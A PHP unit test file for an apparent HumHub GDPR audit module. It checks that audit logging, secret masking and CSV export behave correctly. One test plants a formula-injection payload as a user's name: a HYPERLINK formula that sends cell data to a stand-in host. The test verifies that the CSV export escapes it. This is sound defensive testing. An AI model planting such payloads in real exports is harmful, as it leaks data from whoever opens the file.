<?php

/**
 * @license AGPL-3.0-or-later
 */

namespace gdprTools\unit;

use gdprTools\GdprTestCase;
use humhub\modules\content\models\Content;
use humhub\modules\gdprTools\models\AuditEvent;
use humhub\modules\gdprTools\services\Audit;
use humhub\modules\post\models\Post;
use humhub\modules\space\models\Space;
use humhub\modules\user\jobs\SoftDeleteUser;
use humhub\modules\user\models\User;
use Yii;

/**
 * The capture points on the real models of HumHub: the events are wired
 * (config.php) and carry what the recorder needs.
 */
class AuditTest extends GdprTestCase
{
    public function testStatusChangeIsRecordedWithTheTransition(): void
    {
        $this->becomeUser('Admin');
        $user = User::findOne(['username' => 'User2']);
        $user->status = User::STATUS_DEACTIVATED;
        $user->save(false);

        $row = $this->rows('user', 'deactivated')[0] ?? null;
        $this->assertNotNull($row);
        $this->assertSame(['from' => 'enabled', 'to' => 'deactivated'], $row->getDetailsArray()['status']);
        $this->assertSame(Yii::$app->user->id, (int)$row->actor_user_id);
    }

    public function testSoftDeletionIsRecordedThoughItTriggersNoUpdate(): void
    {
        // softDelete() writes with updateAttributes(): only the dedicated
        // event of the core can see it.
        $user = User::findOne(['username' => 'User3']);
        $user->softDelete();
        $this->assertCount(1, $this->rows('user', 'soft_deleted'));
    }

    public function testTheDeletionRequestKeepsTheAdministrator(): void
    {
        $this->becomeUser('Admin');
        $user = User::findOne(['username' => 'User3']);
        Yii::$app->queue->push(new SoftDeleteUser(['user_id' => $user->id]));

        $requested = $this->rows('user', 'deletion_requested')[0] ?? null;
        $this->assertNotNull($requested);
        $this->assertSame(Yii::$app->user->id, (int)$requested->actor_user_id);
        $this->assertSame('kept', $requested->getDetailsArray()['contributions']);

        // The job ran (instant queue of the tests): its row has no actor.
        $done = $this->rows('user', 'soft_deleted')[0] ?? null;
        $this->assertNotNull($done);
        $this->assertNull($done->actor_user_id);
        $this->assertSame(Audit::SOURCE_QUEUE, (int)$done->source);
        $this->assertFalse(Audit::inJob());
    }

    public function testContentDeletionAndRestoreAreRecorded(): void
    {
        $this->becomeUser('Admin');
        $post = new Post(Space::findOne(['id' => 1]), ['message' => 'secret text of the post']);
        $post->save();
        $content = $post->content;

        $content->getStateService()->delete();
        $content->getStateService()->publish();

        $this->assertCount(1, $this->rows('content', 'soft_deleted'));
        $this->assertCount(1, $this->rows('content', 'restored'));
        $row = $this->rows('content', 'restored')[0];
        $this->assertStringNotContainsString('secret text', (string)$row->details . $row->subject_label);
    }

    public function testSettingsAreRecordedOnlyOutsideTheJobs(): void
    {
        // The unit tests of HumHub run as a web application: a setting
        // written here is an administrative change...
        $this->becomeUser('Admin');
        Yii::$app->settings->set('name', 'Another name');
        $this->assertCount(1, $this->rows('settings', 'changed'));
        $this->assertSame('Another name', $this->rows('settings', 'changed')[0]->getDetailsArray()['value']);

        // ...while the same write inside a queue job is the bookkeeping of
        // a module, never recorded.
        Audit::setInJob(true);
        try {
            Yii::$app->settings->set('name', 'Written by a job');
        } finally {
            Audit::setInJob(false);
        }
        $this->assertCount(1, $this->rows('settings', 'changed'));
    }

    public function testCachesOfTheCoreAreNotRecorded(): void
    {
        $this->becomeUser('Admin');
        Yii::$app->settings->set('theme.var.HumHub.primary', '#123456');
        Yii::$app->getModule('user')->settings->set('group.adminGroupId', 1);
        $this->assertCount(0, $this->rows('settings', 'changed'));

        // Nobody signed in: no hand behind the write.
        Yii::$app->user->logout();
        Yii::$app->settings->set('name', 'Written by nobody');
        $this->assertCount(0, $this->rows('settings', 'changed'));
    }

    public function testTheCsvCannotCarryAFormula(): void
    {
        // HumHub only trims the names: a user may call themselves a formula.
        $user = $this->becomeUser('User2');
        $user->profile->firstname = '=HYPERLINK("https://example.invalid/?"&A1,"x")';
        $user->profile->save(false);
        $this->becomeUser('Admin');
        $user->status = User::STATUS_DEACTIVATED;
        $user->save(false);

        $row = $this->rows('user', 'deactivated')[0] ?? null;
        $this->assertNotNull($row);
        $this->assertStringStartsWith('=HYPERLINK', $row->subject_label, 'The log keeps the name as it is.');
        $cells = array_combine(AuditEvent::CSV_HEADER, $row->csvRow());
        $this->assertStringStartsWith("'=HYPERLINK", $cells['subject'], 'The CSV makes it text.');
        foreach (['+1', '-1', '@SUM(A1)', "\tx", "\r=1"] as $text) {
            $this->assertSame("'" . $text, AuditEvent::csvCell($text));
        }
        $this->assertSame('Sys Admin (admin)', AuditEvent::csvCell('Sys Admin (admin)'));
        $this->assertSame(7, AuditEvent::csvCell(7));
    }

    public function testSecretsAreMasked(): void
    {
        $this->becomeUser('Admin');
        Yii::$app->settings->set('mailerPassword', 'hunter2');
        $row = $this->rows('settings', 'changed')[0] ?? null;
        $this->assertNotNull($row);
        $this->assertStringNotContainsString('hunter2', (string)$row->details);
    }

    public function testTheOwnAccountSettingsAreNotAudited(): void
    {
        $user = $this->becomeUser('User2');
        $user->getSettings()->set('markdownEditorMode', 'raw');
        $this->assertCount(0, $this->rows('settings', 'changed'));
    }

    public function testNothingBreaksWhenTheTableIsGone(): void
    {
        Yii::$app->db->createCommand('RENAME TABLE gdpr_tools_audit_event TO gdpr_tools_audit_event_off')->execute();
        try {
            Audit::record('auth', 'login');
            $this->assertTrue(true);
        } finally {
            Yii::$app->db->createCommand('RENAME TABLE gdpr_tools_audit_event_off TO gdpr_tools_audit_event')->execute();
        }
    }
}
